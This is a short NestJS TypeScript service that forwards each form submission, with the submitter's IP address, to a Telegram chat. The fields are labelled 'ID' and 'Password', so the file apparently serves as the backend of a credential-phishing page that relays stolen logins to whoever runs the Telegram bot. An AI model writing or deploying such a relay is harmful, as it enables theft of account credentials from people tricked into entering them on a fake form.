import { Injectable } from '@nestjs/common';
import { TelegramService } from '../telegram/telegram.service';
import { SubmitFormDto } from './dto/submit-form.dto';

@Injectable()
export class FormService {
  constructor(private telegramService: TelegramService) {}

  async handleSubmit(dto: SubmitFormDto, ip): Promise<void> {
    const text = `
📬 <b>Новая заявка с сайта</b>

👤 <b> ID:</b> ${dto.name}
📧 <b>Password:</b> ${dto.email}

<b>ip</b>${ip}
    `.trim();

    await this.telegramService.sendMessage(text);
  }
}